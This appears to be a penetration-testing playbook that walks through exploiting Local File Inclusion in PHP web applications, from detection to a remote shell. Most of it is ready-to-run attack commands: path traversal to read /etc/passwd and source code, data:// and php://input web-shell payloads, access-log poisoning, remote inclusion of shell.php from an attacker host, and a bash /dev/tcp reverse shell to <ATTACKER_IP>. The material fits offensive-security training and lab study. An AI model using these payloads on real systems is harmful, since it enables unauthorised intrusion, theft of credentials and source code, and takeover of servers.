> **Purpose:** file inclusion is a parameter that takes a filename and loads it. The first win is arbitrary file read; the second is code execution through a wrapper, a log, or an uploaded file. LFI is common in PHP applications, and the escalation path is usually `php://filter` to read source, then `php://input`, `data://`, or log poisoning to run code. Treat every read as a lead: configs hold credentials and source code holds the next bug.

## Detect LFI

### Step 01 — Confirm the parameter loads a file

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS "http://<TARGET_IP>/<PATH>?file=../../../../etc/passwd"
curl -sS "http://<TARGET_IP>/<PATH>?file=/etc/passwd"
curl -sS "http://<TARGET_IP>/<PATH>?file=....//....//....//....//etc/passwd"
curl -sS "http://<TARGET_IP>/<PATH>?file=php://filter/convert.base64-encode/resource=index.php"
```

**Look for:** `root:x:0:0` in the response, or a base64 blob that decodes to source code.
**Decision:** `/etc/passwd` reads → Step 02. Traversal is stripped but the parameter still changes the page → Step 03. The parameter is a fixed template name → the page is not LFI.
**Next:** Step 02.
**Common mistake:** adding `.php` when the code appends its own extension. Test the value that makes the server read a file, not the value you wish it read.
**Evidence:** the request, the path that worked, and the first lines of the file.

### Step 02 — Map the traversal depth

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS "http://<TARGET_IP>/<PATH>?file=../../../../etc/passwd"
curl -sS "http://<TARGET_IP>/<PATH>?file=../../../../../etc/passwd"
curl -sS "http://<TARGET_IP>/<PATH>?file=/etc/passwd%00"
curl -sS "http://<TARGET_IP>/<PATH>?file=....//....//....//etc/passwd"
```

**Look for:** the shallowest path that still reads the file, and whether a null byte or double-dot trick is accepted.
**Decision:** absolute path works → simplest form; keep it. Only relative works → note the depth for later payloads.
**Next:** Step 03.
**Common mistake:** assuming the working directory. Test absolute and several depths; the number of `../` depends on the include path, not on the URL.
**Evidence:** the working traversal string and the file it returned.

## Enumerate

### Step 03 — Read source with php://filter

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS "http://<TARGET_IP>/<PATH>?file=php://filter/convert.base64-encode/resource=<FILE>"
curl -sS "http://<TARGET_IP>/<PATH>?file=php://filter/read=convert.base64-encode/resource=../../../../var/www/html/index.php" | base64 -d
curl -sS "http://<TARGET_IP>/<PATH>?file=php://filter/convert.base64-encode/resource=../../../../etc/php/8.1/apache2/php.ini" | base64 -d | grep -iE "allow_url_include|allow_url_fopen|disable_functions"
```

**Look for:** readable PHP source with credentials, include paths, and database names; `allow_url_include=On` enables wrappers in Step 04.
**Decision:** source reads → search it for credentials and sinks. `allow_url_include` is `Off` → skip `data://` and `php://input`; use log poisoning in Step 05.
**Next:** Step 04 or Step 05.
**Common mistake:** forgetting to decode the base64. The raw response is not source; pipe it through `base64 -d`.
**Evidence:** the source file, its path, and the configuration values found.

## Exploit

### Step 04 — Execute code through a wrapper

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** `allow_url_include=On` for `data://` and `php://input`, or the `expect` extension for `expect://`. Confirm it in Step 03 before trying these.

```bash
curl -sS "http://<TARGET_IP>/<PATH>?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8%2B&cmd=id"
curl -sS -X POST --data '<?php system($_GET["cmd"]); ?>' "http://<TARGET_IP>/<PATH>?file=php://input&cmd=id"
curl -sS "http://<TARGET_IP>/<PATH>?file=expect://id"
```

**Look for:** `uid=` in the response, which proves command execution as the web user.
**Decision:** code runs → Step 07 for a stable shell. Wrappers disabled → Step 05.
**Next:** Step 05 or Step 07.
**Common mistake:** sending `php://input` as a GET request with no body. The payload must be the POST body, and the content type must not be stripped.
**Evidence:** the wrapper, the payload, and the command output.

### Step 05 — Poison a log

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** the web user can read a log file that records your input. This writes attacker-controlled text into a system file; use a lab target only.

```bash
curl -sS "http://<TARGET_IP>/<PATH>?file=../../../../var/log/apache2/access.log" | head
curl -sS "http://<TARGET_IP>/<PATH>" -A '<?php system($_GET["cmd"]); ?>'
curl -sS "http://<TARGET_IP>/<PATH>?file=../../../../var/log/apache2/access.log&cmd=id"
curl -sS "http://<TARGET_IP>/<PATH>?file=../../../../var/log/nginx/access.log&cmd=id"
```

```bash
curl -sS -b "PHPSESSID=<COOKIE_VALUE>" "http://<TARGET_IP>/<PATH>?file=../../../../var/lib/php/sessions/sess_<COOKIE_VALUE>"
```

**Look for:** your User-Agent string in the log, then `uid=` when the same log is included with `cmd=id`.
**Decision:** execution works → Step 07. The log is unreadable → try the session file, `/proc/self/environ`, or an SSH auth log.
**Next:** Step 07.
**Common mistake:** poisoning a log that rotates or is compressed. Confirm the exact path and that your line is still there before including it.
**Evidence:** the log path, the poisoned line, and the command output.

### Step 06 — Test remote file inclusion

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.php
python3 -m http.server 80
curl -sS "http://<TARGET_IP>/<PATH>?file=http://<ATTACKER_IP>/shell.php&cmd=id"
curl -sS "http://<TARGET_IP>/<PATH>?file=\\\\<ATTACKER_IP>\\share\\shell.php&cmd=id"
```

**Look for:** a request from the target in your HTTP log, then `uid=` in the response.
**Decision:** the target fetches your file and executes it → you have RCE. The target fetches but does not execute → it is including data, not PHP; use Step 04 or Step 05.
**Next:** Step 07.
**Common mistake:** hosting the payload on a port the target cannot reach. Use 80/443 and confirm the target's egress first.
**Evidence:** the access log from your server and the command output.

### Step 07 — Turn LFI into a shell

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** code execution from Step 04, 05, or 06. Use a harmless command first and keep the session short.

```bash
curl -sS "http://<TARGET_IP>/<PATH>?file=php://input&cmd=id" --data '<?php system("bash -c \"bash -i >& /dev/tcp/<ATTACKER_IP>/<LOCAL_PORT> 0>&1\""); ?>'
nc -lvnp <LOCAL_PORT>
```

```bash
curl -sS "http://<TARGET_IP>/<PATH>?file=../../../../var/log/apache2/access.log&cmd=id"
curl -sS "http://<TARGET_IP>/<PATH>?file=../../../../var/log/apache2/access.log&cmd=uname%20-a"
```

**Look for:** a reverse connection on your listener, or command output inside the HTTP response.
**Decision:** a shell arrives → local enumeration. Only output returns → stay with the web-shell loop and enumerate files, configs, and cron jobs.
**Next:** Linux privilege escalation.
**Common mistake:** using an interactive `bash -i` payload through a wrapper that waits for EOF. Test with `id` first, then use a non-interactive reverse shell if it hangs.
**Evidence:** the payload, the listener output, and the `id` of the shell.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| `/etc/passwd` reads | Read source (Step 03) | Stop at one file |
| Traversal filtered | Try encoding or `....//` (Step 02) | Assume LFI is impossible |
| Source readable | Look for credentials and sinks | Paste the whole file into the report |
| `allow_url_include=On` | Wrapper RCE (Step 04) | Skip straight to a reverse shell |
| Wrappers disabled | Log poisoning (Step 05) | Keep retrying `data://` |
| RFI works | Host a shell (Step 06) | Host on an unreachable port |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| Page shows the template, not the file | Parameter is not included | Confirm the parameter name |
| `include(): failed to open stream` | Wrong path or disabled wrappers | Check the depth and `allow_url_include` |
| Base64 output is garbage | Wrong filter chain | Use `convert.base64-encode` exactly |
| `data://` does nothing | Wrapper disabled | Use log poisoning or an upload |
| Log include shows no `uid=` | Log not executed or wrong path | Confirm the log is read as PHP |
| Shell connects then dies | Payload needs a TTY | Use a non-interactive shell |

## Evidence

- The vulnerable parameter and the traversal string that worked.
- Each file read, with the path and the sensitive lines.
- The wrapper or log used for execution, and the command output.
- The shell and its user context.
- Cleanup of any uploaded file or poisoned artefact you created.

## References

- `man php`, `man curl`.
- PHP wrappers: <https://www.php.net/manual/en/wrappers.php>
- PortSwigger file inclusion: <https://portswigger.net/web-security/file-path-traversal>

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the locally installed `php` and `curl`. No target was contacted, so every step is **Documented**. Wrapper availability, log paths, and permissions are environment dependent; Steps 04–07 are **Advanced** or **Conditional** and change or abuse the target.
